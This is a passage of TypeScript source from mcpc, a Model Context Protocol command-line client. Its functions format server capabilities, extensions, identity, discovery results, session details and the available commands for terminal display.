 * mcpc can do with it: the annotation is what keeps the list from reading as a promise.
 * Extensions mcpc does not know are still listed, by identifier — a server offering
 * something new is worth seeing, even when mcpc can only name it.
 */
function formatExtensionList(
  capabilities: ServerCapabilities | undefined,
  rendered: readonly string[] = []
): string[] {
  const bullet = chalk.dim('*');
  const caps = capabilities as { extensions?: Record<string, unknown> } | undefined;
  return Object.keys(caps?.extensions ?? {})
    .filter((id) => !rendered.includes(id))
    .map((id) => {
      const extension = findMcpExtension(id);
      if (!extension) {
        return `${bullet} ${id} ${chalk.gray('(unknown extension)')}`;
      }
      const note = extension.support === 'full' ? 'extension' : 'extension, not supported by mcpc';
      return `${bullet} ${extension.label} ${chalk.gray(`(${note})`)}`;
    });
}

/**
 * Bullet list of the capabilities a server actually exposes (empty when it exposes none).
 *
 * Some capabilities are era-dependent: a 2026-07-28 server may still advertise `logging`
 * (log notifications survived) or the 2025 `tasks` capability, but the matching mcpc
 * commands don't work there — `logging/setLevel` was removed from the protocol and tasks
 * moved to the `io.modelcontextprotocol/tasks` extension, which is what the task commands
 * speak on that connection. Annotate those instead of advertising something that only
 * errors out.
 */
function formatCapabilityList(
  capabilities: ServerCapabilities | undefined,
  protocolVersion?: string
): string[] {
  const bullet = chalk.dim('*');
  const isModern = !!protocolVersion && isModernProtocolVersion(protocolVersion);
  const list: string[] = [];

  if (capabilities?.tools) {
    list.push(`${bullet} tools ${capabilities.tools.listChanged ? '(dynamic)' : '(static)'}`);
  }

  if (capabilities?.resources) {
    const features: string[] = [];
    if (capabilities.resources.subscribe) features.push('subscribe');
    if (capabilities.resources.listChanged) features.push('dynamic list');
    const featureStr = features.length > 0 ? ` (supports ${features.join(', ')})` : '';
    list.push(`${bullet} resources${featureStr}`);
  }

  if (capabilities?.prompts) {
    list.push(`${bullet} prompts${capabilities.prompts.listChanged ? ' (dynamic list)' : ''}`);
  }

  if (capabilities?.logging) {
    // Modern era: log notifications still arrive, but logging-set-level is gone
    list.push(`${bullet} logging${isModern ? ` ${chalk.gray('(notifications only)')}` : ''}`);
  }

  if (capabilities?.completions) {
    list.push(`${bullet} completions`);
  }

  if (capabilities?.tasks) {
    const featureStr = capabilities.tasks.requests?.tools?.call ? ' (tools)' : '';
    const note = isModern ? ` ${chalk.gray(`(not usable on MCP ${protocolVersion})`)}` : '';
    list.push(`${bullet} tasks${featureStr}${note}`);
  }

  const rendered: string[] = [];

  const skills = skillsExtensionSettings(capabilities);
  if (skills) {
    // The extension is specified against 2026-07-28 and later, so on a legacy connection
    // its commands would only error out — say so rather than advertise them.
    const note = isModern
      ? skills.directoryRead === true
        ? ' (with directory reads)'
        : ''
      : ` ${chalk.gray(`(not usable on MCP ${protocolVersion})`)}`;
    list.push(`${bullet} Skills${note}`);
    rendered.push(SKILLS_EXTENSION_KEY);
  }

  // The Tasks extension is likewise a 2026-07-28 thing: on a modern connection the
  // generic extension line below says it all, while a 2025-era server declaring it gets
  // the same out-of-era note as Skills (its tasks run through the core protocol there).
  if (!isModern && declaredExtensionSettings(capabilities, TASKS_EXTENSION_KEY)) {
    list.push(`${bullet} Tasks ${chalk.gray(`(extension, not usable on MCP ${protocolVersion})`)}`);
    rendered.push(TASKS_EXTENSION_KEY);
  }

  // Same for Events
  if (!isModern && declaredExtensionSettings(capabilities, EVENTS_EXTENSION_KEY)) {
    list.push(
      `${bullet} Events ${chalk.gray(`(extension, not usable on MCP ${protocolVersion})`)}`
    );
    rendered.push(EVENTS_EXTENSION_KEY);
  }

  // Everything else the server declared, minus the lines just written above.
  list.push(...formatExtensionList(capabilities, rendered));

  return list;
}

/**
 * Format the server identity block: the name/version headline plus the optional
 * `description` and `websiteUrl` a server may advertise in its `serverInfo`.
 *
 * Those two fields are the only human-readable statement of what the server actually is
 * and where it is documented, so they belong next to the name instead of staying a
 * `--json`-only detail. Both are optional — servers that omit them keep the single line.
 * Long descriptions are printed verbatim and left to the terminal to wrap, like
 * instructions and tool descriptions elsewhere in this file.
 */
function formatServerIdentity(serverInfo: Implementation): string[] {
  const lines = [
    chalk.bold('Server:') + ` ${serverInfo.name} (version: ${serverInfo.version || 'N/A'})`,
  ];

  const bullet = chalk.dim('*');
  const description = serverInfo.description?.trim();
  if (description) {
    // Continuation lines of a multi-line description stay aligned under its first line
    const [first, ...rest] = description.split('\n');
    const continuationIndent = ' '.repeat('* Description: '.length);
    lines.push(`${bullet} Description: ${first}`, ...rest.map((line) => continuationIndent + line));
  }

  if (serverInfo.websiteUrl) {
    lines.push(`${bullet} Website: ${theme.cyan(serverInfo.websiteUrl)}`);
  }

  return lines;
}

/**
 * Format the result of a live `server/discover` request (2026-07-28+).
 *
 * Deliberately narrower than {@link formatServerDetails}: it reports what the server just
 * advertised — every protocol version it supports, its capabilities, its instructions —
 * and leaves the connection state and command inventory to `mcpc @session`.
 */
export function formatDiscoverResult(
  result: DiscoverResult,
  target: string,
  negotiatedVersion?: string
): string {
  const lines: string[] = [];
  const bullet = chalk.dim('*');
  const serverInfo = result._meta?.[SERVER_INFO_META_KEY] as Implementation | undefined;

  if (serverInfo) {
    lines.push(...formatServerIdentity(serverInfo));
    lines.push('');
  }

  // Every version on offer, with the one this session negotiated marked — the reason to
  // run this command over reading the cached session info.
  const versions = result.supportedVersions.map((version) =>
    version === negotiatedVersion ? `${version} ${chalk.gray('(negotiated)')}` : version
  );
  lines.push(chalk.bold('Supported protocol versions:') + ` ${versions.join(', ')}`);
  lines.push('');

  lines.push(chalk.bold('Capabilities:'));
  const capabilityList = formatCapabilityList(result.capabilities, negotiatedVersion);
  lines.push(capabilityList.length > 0 ? capabilityList.join('\n') : `${bullet} (none)`);
  lines.push('');

  const instructions = result.instructions?.trim();
  if (instructions) {
    lines.push(chalk.bold('Instructions:'));
    lines.push(chalk.gray('````'));
    lines.push(instructions);
    lines.push(chalk.gray('````'));
    lines.push('');
  }

  // Extension metadata the server attached to its advertisement, beyond its identity
  const extraMeta = Object.entries(result._meta ?? {}).filter(
    ([key]) => key !== SERVER_INFO_META_KEY
  );
  if (extraMeta.length > 0) {
    lines.push(chalk.bold('Metadata:'));
    lines.push(formatObject(Object.fromEntries(extraMeta)));
    lines.push('');
  }

  // Plain footer rather than an indented "↳" hint: this block ends with the server's
  // instructions, which can run for pages, so an indented arrow reads as part of them.
  lines.push(
    chalk.dim(`For session info and available commands, run: ${commandHint(`mcpc ${target}`)}`)
  );

  return lines.join('\n');
}

/**
 * Format server details for human-readable output
 */
export function formatServerDetails(
  details: ServerDetails,
  target: string,
  tools?: Tool[],
  resourceSubscriptions?: ResourceSubscriptionEntry[],
  pinnedProtocolVersion?: string,
  eventSubscriptions?: EventSubscriptionEntry[]
): string {
  const lines: string[] = [];
  const bullet = chalk.dim('*');
  const bt = chalk.gray('`'); // backtick

  const { serverInfo, capabilities, instructions, protocolVersion, connectionMode, transport } =
    details;

  // One line for how mcpc is talking to the server: the negotiated protocol version
  // ("(pinned)" when --protocol-version fixed it), the transport, and whether that
  // transport carries server-side session state. The mode belongs to the transport, not
  // to the version: a 2025-11-25 HTTP server that issues no session id is stateless too,
  // while stdio is always stateful. Mirrored in `--json` as `_mcpc.transport`/`stateless`.
  // Comes first: the connection is what the rest of the screen is reported over.
  // The server's other supported versions stay a `--json`-only detail (supportedVersions).
  if (protocolVersion) {
    const pinned = pinnedProtocolVersion ? ` ${chalk.gray('(pinned)')}` : '';
    const mode = connectionMode && connectionMode !== 'unknown' ? ` (${connectionMode})` : '';
    const via = transport ? chalk.gray(' / ') + `${formatTransportKind(transport)}${mode}` : '';
    lines.push(chalk.bold('MCP:') + ` version ${protocolVersion}${pinned}${via}`);
    lines.push('');
  }

  // Server info
  if (serverInfo) {
    lines.push(...formatServerIdentity(serverInfo));
    lines.push('');
  }

  // Capabilities - only show what the server actually exposes, annotated for the era
  lines.push(chalk.bold('Capabilities:'));
  const capabilityList = formatCapabilityList(capabilities, protocolVersion);
  lines.push(capabilityList.length > 0 ? capabilityList.join('\n') : `${bullet} (none)`);
  lines.push('');

  // Instructions in code block
  const trimmed = instructions ? instructions.trim() : '';
  if (trimmed) {
    lines.push(chalk.bold('Instructions:'));
    lines.push(chalk.gray('````'));
    lines.push(trimmed);
    lines.push(chalk.gray('````'));
    lines.push('');
  }

  // Active resource→file syncs created with resources-subscribe
  if (resourceSubscriptions && resourceSubscriptions.length > 0) {
    lines.push(chalk.bold('Resource subscriptions:'));
    for (const sub of resourceSubscriptions) {
      const status = sub.lastError
        ? theme.red(`sync failing: ${sub.lastError}`)
        : sub.lastSyncedAt
          ? chalk.dim(`synced ${formatTimeAgo(sub.lastSyncedAt)}`)
          : chalk.dim('not synced yet');
      lines.push(`${bullet} ${inBackticks(sub.uri)} → ${sub.filePath} (${status})`);
    }
    lines.push('');
  }

  // Webhooks registered with events-subscribe
  if (eventSubscriptions && eventSubscriptions.length > 0) {
    lines.push(chalk.bold('Event subscriptions:'));
    for (const { name, arguments: args, url, refreshBefore } of eventSubscriptions) {
      const what = [name, ...Object.entries(args ?? {}).map(formatArgPair)].join(' ');
      lines.push(`${bullet} ${inBackticks(what)} → ${url} (${formatExpiry(refreshBefore)})`);
    }
    lines.push('');
  }

  // Tools list (from bridge cache, no extra server call)
  if (tools && tools.length > 0) {
    lines.push(formatToolsCompact(tools, { sessionName: target }));
    lines.push('');
  }

  // Commands, limited to what this server and protocol version support
  const commands: string[] = [];
  const addCommand = (name: string, args = ''): void => {
    if (isSessionCommandSupported(name, details)) {
      const example = commandExample(`mcpc ${target} ${name}${args && ` ${args}`}`);
      commands.push(`${bullet} ${bt}${example}${bt}`);
    }
  };

  addCommand('tools-list', '[--full]');
  addCommand('tools-get', '<name>');
  addCommand('tools-call', '<name> [arg1:=val1 ... | <args-json> | <stdin]');
  addCommand('resources-list');
  addCommand('resources-read', '<uri> [-o <file>]');
  addCommand('resources-subscribe', '<uri> <file>');
  addCommand('skills-list');
  addCommand('skills-get', '<name> [file] [--raw]');
  addCommand('resources-directory-read', '<uri>');
  addCommand('events-list');
  addCommand('events-get', '<name>');
  addCommand('events-poll', '<name> [arg1:=val1 ...] [--cursor <cursor>] [--wait]');
  addCommand('events-stream', '<name> [arg1:=val1 ...]');
  addCommand('events-subscribe', '<name> <url> [arg1:=val1 ...] --secret <secret>');
  addCommand('prompts-list');
  addCommand('prompts-get', '<name> [arg1:=val1 ... | <args-json> | <stdin]');
  addCommand(
    'completion-complete',
    'prompt|resource <ref> <arg1:=val1 ... | <args-json> | <stdin>'
  );
  addCommand('tasks-list');
  addCommand('tasks-get', '<taskId>');
  addCommand('tasks-result', '<taskId>');
  addCommand('tasks-cancel', '<taskId>');
  addCommand('logging-set-level', '<lvl>');

  if (target.startsWith('@')) {
    commands.push(`${bullet} ${bt}${commandExample(`mcpc ${target} logs`)}${bt}`);
  }

  if (commands.length > 0) {
    lines.push(chalk.bold('Available commands:'));
    lines.push(commands.join('\n'));
    lines.push('');
  }

  // Debugging hint: how to view logs (only shown for sessions, i.e. @name targets)
  if (target.startsWith('@')) {
    lines.push(chalk.dim(`For session logs, run: ${commandHint(`mcpc ${target} logs`)}`));
    lines.push(chalk.dim(`Log file: ${getBridgeLogPath(target)}`));
    lines.push('');
  }

  return lines.join('\n');
}

/**
 * Format a JSON output help line with backtick-style Markdown formatting.
 * Optional schemaUrl adds a "Schema:" link for AI agents — pass several (e.g. one per
 * protocol era) to get one per line, each aligned under the first.
 */
export function jsonHelp(
  description: string,
  shape?: string,
  schemaUrl?: string | string[]
): string {
  const line = shape ? `  ${description}:\n  ${shape}` : `  ${description}`;
  const urls = schemaUrl === undefined ? [] : [schemaUrl].flat();
  const schemaIndent = '\n' + ' '.repeat('  Schema: '.length);
  const link = urls.length > 0 ? `\n  Schema: ${urls.join(schemaIndent)}` : '';
  return `\n${chalk.bold('JSON output (--json):')}\n${line}${link}\n`;
}
